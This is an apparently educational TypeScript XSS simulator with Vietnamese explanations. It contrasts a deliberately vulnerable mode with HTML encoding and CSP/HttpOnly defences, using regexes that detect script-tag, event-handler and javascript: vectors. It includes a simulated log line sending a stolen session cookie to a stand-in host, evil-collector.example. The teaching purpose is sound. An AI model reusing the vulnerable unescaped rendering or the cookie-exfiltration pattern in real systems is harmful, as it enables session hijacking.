export type XssDefenseMode = 'vulnerable' | 'html_encode' | 'csp_httponly';
export type XssType = 'stored' | 'reflected';

export interface XssEvaluation {
  rawInput: string;
  encodedHtml: string;
  renderedDomPreview: string;
  hasXssVector: boolean;
  vectorKind: 'script_tag' | 'event_handler' | 'js_uri' | 'none';
  executed: boolean;
  blockedBy: 'none' | 'html_encoding' | 'csp';
  triggeredAlertText: string | null;
  exfiltratedCookie: string | null;
  consoleLogs: Array<{ level: 'info' | 'warn' | 'error'; message: string }>;
  explanation: string;
}

export function escapeHtml(input: string): string {
  return input
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#39;');
}

function detectXssVector(input: string): {
  hasVector: boolean;
  kind: 'script_tag' | 'event_handler' | 'js_uri' | 'none';
  jsSnippet: string;
} {
  const scriptMatch = input.match(/<script\b[^>]*>([\s\S]*?)<\/script>/i);
  if (scriptMatch) {
    return { hasVector: true, kind: 'script_tag', jsSnippet: scriptMatch[1] || 'alert(1)' };
  }

  const eventMatch = input.match(
    /<[a-z]+\b[^>]*\bon(error|load|click|mouseover|focus)\s*=\s*["']?([^"'>]+)["']?[^>]*>/i
  );
  if (eventMatch) {
    return { hasVector: true, kind: 'event_handler', jsSnippet: eventMatch[2] || 'alert(1)' };
  }

  const jsUriMatch = input.match(/href\s*=\s*["']?\s*javascript:([^"'>\s]+)/i);
  if (jsUriMatch) {
    return { hasVector: true, kind: 'js_uri', jsSnippet: jsUriMatch[1] || 'alert(1)' };
  }

  return { hasVector: false, kind: 'none', jsSnippet: '' };
}

function extractAlertMessage(jsSnippet: string): string | null {
  const alertMatch = jsSnippet.match(/alert\s*\(\s*(['"`]?)(.*?)\1\s*\)/i);
  if (!alertMatch) return null;
  const rawArg = alertMatch[2].trim();
  if (/document\.cookie/i.test(rawArg)) {
    return 'session_id=sv_auth_9912a; role=student';
  }
  if (/document\.domain/i.test(rawArg)) {
    return 'websecuritylab.local';
  }
  return rawArg || 'XSS';
}

export function evaluateXss(
  input: string,
  defenseMode: XssDefenseMode,
  xssType: XssType
): XssEvaluation {
  const encodedHtml = escapeHtml(input);
  const vector = detectXssVector(input);
  const logs: Array<{ level: 'info' | 'warn' | 'error'; message: string }> = [];

  if (!vector.hasVector) {
    return {
      rawInput: input,
      encodedHtml,
      renderedDomPreview:
        xssType === 'reflected'
          ? `<h3>Kết quả tìm kiếm cho: ${encodedHtml}</h3>`
          : `<div class="comment">${encodedHtml}</div>`,
      hasXssVector: false,
      vectorKind: 'none',
      executed: false,
      blockedBy: 'none',
      triggeredAlertText: null,
      exfiltratedCookie: null,
      consoleLogs: [
        {
          level: 'info',
          message: 'Trình duyệt phân tích DOM bình thường, không phát hiện mã thực thi JavaScript.',
        },
      ],
      explanation:
        'Nội dung chỉ chứa văn bản thông thường nên trình duyệt hiển thị trực tiếp dưới dạng Text Node.',
    };
  }

  if (defenseMode === 'html_encode') {
    logs.push({
      level: 'info',
      message: `Output Encoding: Ký tự '<' và '>' đã được mã hóa thành '&lt;' và '&gt;' trước khi chèn vào DOM.`,
    });
    return {
      rawInput: input,
      encodedHtml,
      renderedDomPreview:
        xssType === 'reflected'
          ? `<h3>Kết quả tìm kiếm cho: ${encodedHtml}</h3>`
          : `<div class="comment">${encodedHtml}</div>`,
      hasXssVector: true,
      vectorKind: vector.kind,
      executed: false,
      blockedBy: 'html_encoding',
      triggeredAlertText: null,
      exfiltratedCookie: null,
      consoleLogs: logs,
      explanation:
        'Các ký tự đặc biệt HTML (<, >, ", \') đã được chuyển đổi thành HTML Entities (&lt;, &gt;, &quot;, &#39;). Trình duyệt chỉ hiển thị nguyên văn chuỗi văn bản mà không biên dịch thành thẻ HTML hay JavaScript.',
    };
  }

  if (defenseMode === 'csp_httponly') {
    logs.push({
      level: 'error',
      message:
        `[CSP Violation] Refused to execute inline script / event handler because it violates Content Security Policy directive: "script-src 'self'".`,
    });
    logs.push({
      level: 'warn',
      message:
        `[Cookie Protection] Cookie 'session_id' có cờ HttpOnly nên JavaScript (document.cookie) không thể đọc được.`,
    });

    return {
      rawInput: input,
      encodedHtml,
      renderedDomPreview:
        xssType === 'reflected'
          ? `<h3>Kết quả tìm kiếm cho: ${input}</h3>`
          : `<div class="comment">${input}</div>`,
      hasXssVector: true,
      vectorKind: vector.kind,
      executed: false,
      blockedBy: 'csp',
      triggeredAlertText: null,
      exfiltratedCookie: null,
      consoleLogs: logs,
      explanation:
        "Dù mã HTML vẫn lọt vào DOM do thiếu mã hóa đầu ra, tiêu đề HTTP Content-Security-Policy (script-src 'self') đã ngăn trình duyệt chạy inline script/event handler, đồng thời cờ HttpOnly bảo vệ cookie phiên khỏi bị đọc trộm.",
    };
  }

  // Vulnerable mode
  const alertText = extractAlertMessage(vector.jsSnippet);
  const stealsCookie = /document\.cookie|fetch\s*\(|Image\s*\(/i.test(vector.jsSnippet);
  const stolenCookie = stealsCookie ? 'session_id=sv_auth_9912a; role=student' : null;

  logs.push({
    level: 'warn',
    message: `[DOM Sink] Đã chèn trực tiếp HTML chưa lọc qua innerHTML (${vector.kind}).`,
  });
  if (alertText) {
    logs.push({
      level: 'error',
      message: `[JS Executed] Thực thi hộp thoại alert("${alertText}") trong ngữ cảnh nguồn uniportal.edu.vn.`,
    });
  }
  if (stolenCookie) {
    logs.push({
      level: 'error',
      message: `[Network Exfiltration] GET https://evil-collector.example/steal?cookie=${encodeURIComponent(stolenCookie)}`,
    });
  }

  return {
    rawInput: input,
    encodedHtml,
    renderedDomPreview:
      xssType === 'reflected'
        ? `<h3>Kết quả tìm kiếm cho: ${input}</h3>`
        : `<div class="comment">${input}</div>`,
    hasXssVector: true,
    vectorKind: vector.kind,
    executed: true,
    blockedBy: 'none',
    triggeredAlertText: alertText || (stolenCookie ? null : 'Script đã chạy thành công!'),
    exfiltratedCookie: stolenCookie,
    consoleLogs: logs,
    explanation:
      xssType === 'stored'
        ? 'Payload độc hại được lưu vào CSDL bình luận và tự động thực thi mỗi khi bất kỳ người dùng nào tải trang, cho phép đánh cắp Cookie phiên hoặc mạo danh thao tác.'
        : 'Tham số trên URL được máy chủ phản chiếu thẳng vào trang HTML mà không mã hóa, khiến mã JavaScript chạy ngay khi nạn nhân bấm vào liên kết bẫy.',
  };
}
